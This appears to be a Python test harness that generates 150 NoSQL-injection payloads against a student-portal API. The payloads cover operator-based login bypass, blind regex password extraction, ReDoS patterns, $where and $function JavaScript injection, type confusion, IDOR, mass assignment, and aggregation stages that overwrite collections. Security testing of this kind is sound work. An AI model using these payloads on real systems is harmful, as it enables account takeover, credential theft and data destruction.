"""150 NoSQL-injection payloads in five groups.

Every payload is sent by an authenticated *student* (s000001) or anonymously to /login.
Benign equivalents of each request would return nothing / change nothing, so any
data returned, login granted or state changed is evidence the attack worked.
"""
import re

NOMATCH = "Zqxj Nomatch"   # literal name that matches no student


def build(creds):
    admin_pw = "Adm1n!Portal2026"
    victim = creds[1]                 # s000002
    P = []

    def add(group, ep, body, note):
        P.append({"id": f"{group[:2].upper()}{len([p for p in P if p['group'] == group]) + 1:02d}",
                  "group": group, "endpoint": ep, "body": body, "note": note})

    # ------------------------------------------------ 1. operator injection (35)
    G = "operator_injection"
    for tgt in ("admin", "registrar", victim["username"]):
        for op in ({"$ne": None}, {"$ne": ""}, {"$gt": ""}, {"$exists": True},
                   {"$nin": ["x"]}):
            add(G, "/login", {"username": tgt, "password": op}, f"auth bypass {tgt} {list(op)[0]}")
    add(G, "/login", {"username": {"$ne": None}, "password": {"$ne": None}}, "login as first user")
    add(G, "/login", {"username": {"$in": ["admin", "root"]}, "password": {"$ne": 1}}, "$in admin")
    add(G, "/login", {"username": {"$gt": ""}, "password": {"$gt": ""}}, "both $gt")
    add(G, "/login", {"username": "admin", "password": {"$type": "string"}}, "$type")
    add(G, "/login", {"username": "admin", "password": {"$not": {"$eq": "x"}}}, "$not")
    add(G, "/login", {"username": "admin", "password": {"$gte": " "}}, "$gte")
    add(G, "/login", {"username": "admin", "password": {"$lt": "~"}}, "$lt")
    for v in ({"$ne": None}, {"$gt": ""}, {"$exists": True}, {"$nin": []}, {"$type": 2},
              {"$not": {"$eq": NOMATCH}}):
        add(G, "/search", {"name": v}, f"dump via name {list(v)[0]}")
    add(G, "/search", {"name": NOMATCH, "filters": {"name": {"$exists": True}}}, "filter override")
    add(G, "/search", {"filters": {"$or": [{"name": NOMATCH}, {"gpa": {"$gte": 0}}]}}, "$or")
    add(G, "/search", {"programme": {"$ne": "x"}}, "programme $ne")
    add(G, "/search", {"programme": {"$in": ["Data Science", "Psychology"]}, "name": {"$gt": ""}}, "$in")
    add(G, "/search", {"name": NOMATCH, "filters": {"name": {"$ne": NOMATCH}}, "fields": ["email", "phone"]}, "override+private fields")
    add(G, "/search", {"filters": {"$nor": [{"name": NOMATCH}]}}, "$nor")
    add(G, "/search", {"name": NOMATCH, "filters": {"name": {"$nin": [NOMATCH]}}}, "$nin override")
    assert len([p for p in P if p["group"] == G]) == 35

    # ------------------------------------------------ 2. regex-based extraction (30)
    G = "regex_extraction"
    for k in range(1, 7):
        add(G, "/login", {"username": "admin", "password": {"$regex": "^" + re.escape(admin_pw[:k])}},
            f"blind char-by-char extraction, prefix {k}")
    for k in range(1, 5):
        add(G, "/login", {"username": victim["username"],
                          "password": {"$regex": "^" + re.escape(victim["password"][:k])}},
            f"victim prefix {k}")
    add(G, "/login", {"username": {"$regex": "^adm"}, "password": {"$regex": ".*"}}, "user+pw regex")
    add(G, "/login", {"username": {"$regex": "^reg"}, "password": {"$regex": "^."}}, "registrar regex")
    add(G, "/login", {"username": "admin", "password": {"$regex": "^.{16}$"}}, "length oracle")
    add(G, "/login", {"username": "admin", "password": {"$regex": "^[A-Z]"}}, "charset oracle")
    for s in (".*", "^.", "a|e", "[a-z]", "^[A-M]", ".+", "(?i)j.*", "\\w+", "^\\S+ \\S+$", "^(?!Zqxj)"):
        add(G, "/search", {"name": s}, f"raw regex string {s}")
    add(G, "/search", {"name": ".*", "fields": ["email", "phone", "gpa"]}, "regex + private fields")
    add(G, "/search", {"name": {"$regex": ".*"}}, "$regex object")
    add(G, "/search", {"filters": {"email": {"$regex": "^s0000"}}, "fields": ["email"]}, "email regex leak")
    add(G, "/search", {"name": "^(([a-z])+.)+[A-Z]([a-z])+$"}, "ReDoS pattern")
    add(G, "/search", {"name": "(a|aa)+$"}, "ReDoS alternation")
    add(G, "/search", {"filters": {"address": {"$regex": "Selangor|Kuala"}}, "fields": ["address"]}, "address regex leak")
    assert len([p for p in P if p["group"] == G]) == 30

    # ------------------------------------------------ 3. JavaScript ($where) injection (30)
    G = "js_where_injection"
    for s in ("5 || true", "5 || 1==1", "5 || this.name.length > 0", "5 || this.email.match(/s0/)",
              "5 || this.gpa >= 0", "5 || Object.keys(this).length > 0", "5 || (function(){return true})()",
              "5 || this.status == 'active'", "5 || !false", "5 || this.year > 0",
              "5 || sleep(2) || false", "5 || (function(){var d=new Date();while(new Date()-d<2){};return false})()",
              "5 || this.constructor.constructor('return true')()", "5 || [1].length", "5 || typeof this === 'object'",
              "5 || this.password != null", "5 || 'a'=='a'", "-1"):
        add(G, "/search", {"min_gpa": s}, f"$where string concat: {s}")
    for w in ("true", "this.gpa >= 0", "function(){return true}", "sleep(2) || true",
              "this.name.match(/^A/)", "Object.keys(this).length > 3"):
        add(G, "/search", {"filters": {"$or": [{"$where": w}, {"name": NOMATCH}]}},
            f"$where key injection: {w}")
    add(G, "/report", {"stages": [{"$addFields": {"x": {"$function": {
        "body": "function(){return 'PWN'}", "args": [], "lang": "js"}}}}]}, "$function")
    add(G, "/report", {"stages": [{"$match": {"$where": "true"}}]}, "$where in $match")
    add(G, "/report", {"stages": [{"$project": {"x": {"$function": {
        "body": "function(){sleep(2); return 'PWN'}", "args": [], "lang": "js"}}}}]}, "$function sleep")
    add(G, "/report", {"group_by": "programme", "stages": [{"$group": {"_id": None, "x": {"$accumulator": {
        "init": "function(){return 'PWN'}", "accumulate": "function(s){return s}",
        "accumulateArgs": [], "merge": "function(a,b){return a}", "lang": "js"}}}}]}, "$accumulator")
    add(G, "/report", {"stages": [{"$addFields": {"x": {"$function": {
        "body": "function(){return typeof db}", "args": [], "lang": "js"}}}}]}, "$function env probe")
    add(G, "/report", {"stages": [{"$addFields": {"x": {"$function": {
        "body": "function(){return 'PWN'+Math.random()}", "args": [], "lang": "js"}}}}]}, "$function rand")
    assert len([p for p in P if p["group"] == G]) == 30

    # ------------------------------------------------ 4. type confusion (30)
    G = "type_confusion"
    for v in ([], ["x"], 123, True, None, {}, 0, 1.5):
        add(G, "/login", {"username": "admin", "password": v}, f"password as {type(v).__name__}")
    me = creds[0]["student_id"]
    for upd in ({"email": 12345}, {"email": ["a@b.com"]}, {"email": {"x": 1}}, {"email": "not-an-email"},
                {"phone": True}, {"phone": 1.5}, {"phone": "call me"}, {"address": []}, {"address": {"a": 1}},
                {"address": None}, {"address": ""}, {"email": None}, {"phone": ["+60"]}, {"address": 42}):
        add(G, "/profile/update", {"student_id": me, "updates": upd}, f"wrong type/format {upd}")
    for b in ({"min_gpa": "abc"}, {"min_gpa": []}, {"name": 123}, {"name": []}, {"name": True},
              {"programme": []}, {"min_gpa": {"x": 1}}, {"min_gpa": True}):
        add(G, "/search", b, f"search type {b}")
    assert len([p for p in P if p["group"] == G]) == 30

    # ------------------------------------------------ 5. privilege abuse (25)
    G = "privilege_abuse"
    for c in creds[1:6]:
        add(G, "/profile/update", {"student_id": c["student_id"], "updates": {"email": "pwned@evil.com"}},
            f"IDOR update {c['student_id']}")
    for f in ({"$ne": ""}, {"$gt": ""}, {"$regex": "^S00000"}):
        add(G, "/profile/update", {"student_id": f, "updates": {"phone": "+60 00-000 0000"}}, f"mass update {list(f)[0]}")
    for u in ({"gpa": 4.0}, {"status": "graduated"}, {"role": "admin"}, {"programme": "Data Science"}, {"year": 4}):
        add(G, "/profile/update", {"student_id": me, "updates": u}, f"mass assignment {u}")
    add(G, "/profile/update", {"student_id": me, "updates": {"$inc": {"gpa": 1}}}, "$inc gpa")
    add(G, "/profile/update", {"student_id": me, "updates": {"$unset": {"email": ""}}}, "$unset email")
    add(G, "/profile/update", {"student_id": me, "updates": {"$rename": {"gpa": "gpa_old"}}}, "$rename gpa")
    add(G, "/report", {"stages": [{"$out": "students_copy"}]}, "$out exfil collection")
    add(G, "/report", {"stages": [{"$merge": {"into": "users"}}]}, "$merge into users")
    add(G, "/report", {"stages": [{"$lookup": {"from": "users", "pipeline": [], "as": "u"}}]}, "$lookup users")
    add(G, "/report", {"stages": [{"$lookup": {"from": "users", "pipeline": [{"$match": {"role": "admin"}}], "as": "u"}}]}, "$lookup admin")
    add(G, "/report", {"stages": [{"$unionWith": "users"}]}, "$unionWith users")
    add(G, "/report", {"stages": [{"$out": "students"}]}, "$out overwrite students")
    add(G, "/profile/update", {"student_id": victim["student_id"], "updates": {"$set": {"status": "suspended"}}},
        "IDOR suspend victim")
    add(G, "/report", {"group_by": "status"}, "student calls staff-only report")
    add(G, "/report", {"group_by": "programme"}, "student calls staff-only report 2")
    assert len([p for p in P if p["group"] == G]) == 25
    return P
